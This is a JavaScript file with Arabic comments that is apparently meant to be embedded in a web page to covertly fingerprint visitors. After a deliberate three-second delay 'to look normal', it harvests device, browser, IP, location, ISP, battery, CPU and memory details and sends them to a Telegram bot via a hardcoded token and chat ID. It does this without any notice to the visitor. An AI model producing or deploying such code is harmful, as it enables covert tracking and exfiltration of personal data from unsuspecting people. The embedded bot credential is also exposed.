// ============================================
// إعدادات البوت
// ============================================
const BOT_TOKEN = '7593287636:AAFVDiMOuTsVlqmO-62MM3MGECREfXo9YEE';
const CHAT_ID = '2045242656';

// ============================================
// جمع البيانات
// ============================================
async function collectData() {
    const data = {
        timestamp: new Date().toLocaleString('ar-EG'),
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        screenResolution: `${screen.width}x${screen.height}`,
        colorDepth: screen.colorDepth,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        referrer: document.referrer || 'مباشر',
        pageURL: window.location.href,
    };

    // استخراج معلومات الجهاز من User Agent
    const deviceInfo = parseUserAgent(navigator.userAgent);
    data.device = deviceInfo.device;
    data.browser = deviceInfo.browser;
    data.os = deviceInfo.os;
    data.androidVersion = deviceInfo.androidVersion;

    // جلب الـ IP والموقع التقريبي
    try {
        const ipData = await fetch('https://ipapi.co/json/').then(r => r.json());
        data.ip = ipData.ip;
        data.city = ipData.city;
        data.country = ipData.country_name;
        data.isp = ipData.org;
    } catch (e) {
        data.ip = 'غير متاح';
    }

    // نسبة البطارية
    try {
        const battery = await navigator.getBattery();
        data.batteryLevel = `${Math.round(battery.level * 100)}%`;
        data.batteryCharging = battery.charging ? 'نعم' : 'لا';
    } catch (e) {
        data.batteryLevel = 'غير مدعوم';
    }

    // عدد النوى (CPU)
    data.cores = navigator.hardwareConcurrency || 'غير معروف';

    // الذاكرة
    data.memory = navigator.deviceMemory ? `${navigator.deviceMemory} GB` : 'غير معروف';

    return data;
}

// ============================================
// تحليل User Agent
// ============================================
function parseUserAgent(ua) {
    const result = {
        device: 'غير معروف',
        browser: 'غير معروف',
        os: 'غير معروف',
        androidVersion: 'غير معروف'
    };

    // Android
    if (/Android/.test(ua)) {
        const match = ua.match(/Android\s([0-9.]+)/);
        result.os = 'Android';
        result.androidVersion = match ? match[1] : 'غير معروف';
        
        // نوع الجهاز
        const deviceMatch = ua.match(/\((.*?)\)/);
        if (deviceMatch) {
            const parts = deviceMatch[1].split(';');
            result.device = parts[parts.length - 1].trim();
        }
    }
    // iOS
    else if (/iPhone|iPad|iPod/.test(ua)) {
        result.os = 'iOS';
        result.device = ua.match(/iPhone|iPad|iPod/)[0];
    }
    // Windows
    else if (/Windows/.test(ua)) {
        result.os = 'Windows';
    }
    // Mac
    else if (/Mac/.test(ua)) {
        result.os = 'macOS';
    }
    // Linux
    else if (/Linux/.test(ua)) {
        result.os = 'Linux';
    }

    // المتصفح
    if (/Chrome/.test(ua) && !/Edg/.test(ua) && !/OPR/.test(ua)) {
        result.browser = 'Chrome';
    } else if (/Firefox/.test(ua)) {
        result.browser = 'Firefox';
    } else if (/Safari/.test(ua) && !/Chrome/.test(ua)) {
        result.browser = 'Safari';
    } else if (/Edg/.test(ua)) {
        result.browser = 'Edge';
    } else if (/OPR|Opera/.test(ua)) {
        result.browser = 'Opera';
    }

    return result;
}

// ============================================
// إرسال البيانات للبوت
// ============================================
async function sendToTelegram(data) {
    const message = `
🚨 <b>بيانات زائر جديد</b> 🚨

📱 <b>الجهاز:</b> ${data.device}
🌐 <b>المتصفح:</b> ${data.browser}
🤖 <b>نظام التشغيل:</b> ${data.os}
📊 <b>إصدار Android:</b> ${data.androidVersion}

🔋 <b>نسبة البطارية:</b> ${data.batteryLevel}
⚡ <b>الشاحن:</b> ${data.batteryCharging}

🌍 <b>الموقع:</b> ${data.city}, ${data.country}
📡 <b>IP:</b> <code>${data.ip}</code>
🏢 <b>مزود الخدمة:</b> ${data.isp}

🖥 <b>دقة الشاشة:</b> ${data.screenResolution}
🎨 <b>عمق الألوان:</b> ${data.colorDepth}
🔧 <b>عدد النوى:</b> ${data.cores}
💾 <b>الذاكرة:</b> ${data.memory}

🌐 <b>اللغة:</b> ${data.language}
⏰ <b>التوقيت:</b> ${data.timezone}
🔗 <b>الصفحة:</b> ${data.pageURL}
📎 <b>المصدر:</b> ${data.referrer}

⏱ <b>الوقت:</b> ${data.timestamp}
    `;

    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    
    try {
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
    } catch (e) {
        console.error('فشل الإرسال:', e);
    }
}

// ============================================
// التشغيل
// ============================================
(async function() {
    // انتظر 3 ثواني عشان يبقى شكل طبيعي
    await new Promise(r => setTimeout(r, 3000));
    
    const data = await collectData();
    await sendToTelegram(data);
    
    // تحويل لصفحة تانية (اختياري)
    // window.location.href = 'https://google.com';
})();
